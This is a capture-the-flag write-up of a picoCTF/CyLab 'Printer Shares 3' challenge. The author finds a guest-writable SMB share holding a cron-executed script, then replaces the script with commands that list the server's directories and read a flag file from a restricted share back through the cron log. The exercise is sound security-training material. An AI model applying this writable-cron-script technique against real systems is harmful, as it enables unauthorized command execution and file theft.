# Printer Shares 3 #

## Overview ##

Difficulty: Hard

Category: [General Skills](../)

Tags: `#generalskills #smb #shares #cron`

## Description ##

I accidentally left the debug script in place… Well, I think that's fine - No one could possibly access my super secure directory.

## Approach ##

Using experience from [Printer Shares](../Printer%20Shares/Printer%20Shares.md) after connecting to the challenge server, `smbclient` was used to list available shares :

    $ nc -vz xebec.cylabacademy.net 18007
    Connection to xebec.cylabacademy.net (77.113.98.131) 18007 port [tcp/*] succeeded!

    $ smbclient -L //xebec.cylabacademy.net -p 18007 -N
    
    	    Sharename       Type      Comment
  	    ---------       ----      -------
	    shares          Disk      Public Share With Guests
	    secure-shares   Disk      Printer for internal usage only
	    IPC$            IPC       IPC Service (Samba 4.19.5-Ubuntu)
    SMB1 disabled -- no workgroup available

Listing the contents of the `shares` public share we see :

    $ smbclient //xebec.cylabacademy.net/shares -p 18007 -N -c 'ls'
      .                                   D        0  Wed Dec 30 07:16:01 2026
      ..                                  D        0  Wed Dec 30 07:16:01 2026
      script.sh                           N       73  Wed Sep 23 10:29:21 2026
      cron.log                            N      129  Wed Dec 30 07:18:01 2026
    
        	65536 blocks of size 1024. 58688 blocks available

Fetching the two files and inspecting their contents :

    $ smbclient //xebec.cylabacademy.net/shares -p 18007 -N -c 'get script.sh'
    getting file \script.sh of size 73 as script.sh (0.1 KiloBytes/sec) (average 0.1 KiloBytes/sec)
    
    $ smbclient //xebec.cylabacademy.net/shares -p 18007 -N -c 'get cron.log'
    getting file \cron.log of size 172 as cron.log (0.2 KiloBytes/sec) (average 0.2 KiloBytes/sec)
    
    $ cat script.sh 
    #!/bin/bash
    # this script runs every minute
    echo "Health Check: $(date)"
    
    $ cat cron.log 
    Health Check: Tue Dec 29 20:46:01 UTC 2026
    Health Check: Tue Dec 29 20:47:01 UTC 2026
    Health Check: Tue Dec 29 20:48:01 UTC 2026
    Health Check: Tue Dec 29 20:49:01 UTC 2026

Before going any further, I tried listing the second share `secure-shares` to verify access was prevented as expected without credentials :

    $ smbclient //xebec.cylabacademy.net/secure-shares -p 18007 -N -c 'ls'
    tree connect failed: NT_STATUS_ACCESS_DENIED

From the public `shares` it looks like a cronjob was configured to execute the script once a minute, I modified the script locally to append a `echo "Dir List: $(ls)"` entry to test if I could successfully replace the script, have it run next time the cronjob triggered, adding further information about the system to the `cron.log`.

    $ smbclient //xebec.cylabacademy.net/shares -p 18007 -N -c 'put script.sh'
    putting file script.sh as \script.sh (0.1 kb/s) (average 0.1 kb/s)

    (... waiting for cronjob to run, listing filesystem for increase in `cron.log` size ...)

    $ smbclient //xebec.cylabacademy.net/shares -p 18007 -N -c 'get cron.log'
    getting file \cron.log of size 588 as cron.log (0.7 KiloBytes/sec) (average 0.7 KiloBytes/sec)

    $ cat cron.log 
    Health Check: Tue Dec 29 20:46:01 UTC 2026
    Health Check: Tue Dec 29 20:47:01 UTC 2026
    Health Check: Tue Dec 29 20:48:01 UTC 2026
    Health Check: Tue Dec 29 20:49:01 UTC 2026
    Health Check: Tue Dec 29 20:50:01 UTC 2026
    Health Check: Tue Dec 29 20:51:01 UTC 2026
    Health Check: Tue Dec 29 20:52:01 UTC 2026
    Health Check: Tue Dec 29 20:53:01 UTC 2026
    Health Check: Tue Dec 29 20:54:01 UTC 2026
    Health Check: Tue Dec 29 20:55:01 UTC 2026
    Health Check: Tue Dec 29 20:56:01 UTC 2026
    Health Check: Tue Dec 29 20:57:01 UTC 2026
    Health Check: Tue Dec 29 20:58:01 UTC 2026
    Dir List: cron.log
    script.sh

Listing of the the current working folder was successfully logged to the `cron.log`. From here I gradually added further commands to `script.sh` as I navigate the remote system, the accumulation of was :

    $ cat script.sh
    #!/bin/bash
    # this script runs every minute
    echo "Health Check: $(date)"
    echo "Dir List: $(ls /)"
    echo "Curr Folder: $(pwd)"
    echo "challenge list: $(ls ../)"
    echo "secret-shares: $(ls ../secure-shares)"

Using `pwd` to identify where the `script.sh` was running from and hence the mountpoint for the public `shares`. Then with the assumption `secure-shares` may also be mounted from within `/challenge` I located and listed the contents of `secure-shares` to the `cron.log`.

    $ cat cron.log
    .
    .
    (snip - older log contents)
    .
    .
    Health Check: Tue Dec 29 21:05:01 UTC 2026
    Dir List: bin
    boot
    challenge
    dev
    etc
    home
    lib
    lib.usr-is-merged
    lib64
    media
    mnt
    opt
    proc
    root
    run
    sbin
    srv
    sys
    tmp
    usr
    var
    Curr Folder: /challenge/shares
    challenge list: metadata.json
    secure-shares
    shares
    start.sh
    secret-shares: flag.txt

And there is our flag file, located in `/challenge/secure-shares/flag.txt`.

## Solution ##

The cleaned up modified `script.sh` used was :

    $ cat script.sh 
    #!/bin/bash
    # this script runs every minute
    echo "Health Check: $(date)"
    echo "flag: $(cat ../secure-shares/flag.txt)"

Which dumped the flag to the `cron.log` on next run :

    $ smbclient //xebec.cylabacademy.net/shares -p 46416 -N -c 'get cron.log'
    getting file \cron.log of size 1649 as cron.log (1.9 KiloBytes/sec) (average 1.9 KiloBytes/sec)

    $ cat cron.log
    .
    .
    (snip - older log contents)
    .
    .
    Health Check: Tue Dec 29 21:06:01 UTC 2026
    flag: academy{...........redacted.............}

Where the actual flag value has been redacted for the purposes of this write up.

(Having missed the picoCTF-2026 event, I'm still slowly working my way through the challenges in my own time - by this time picoCTF has moved its new CyLab Security Academy home)
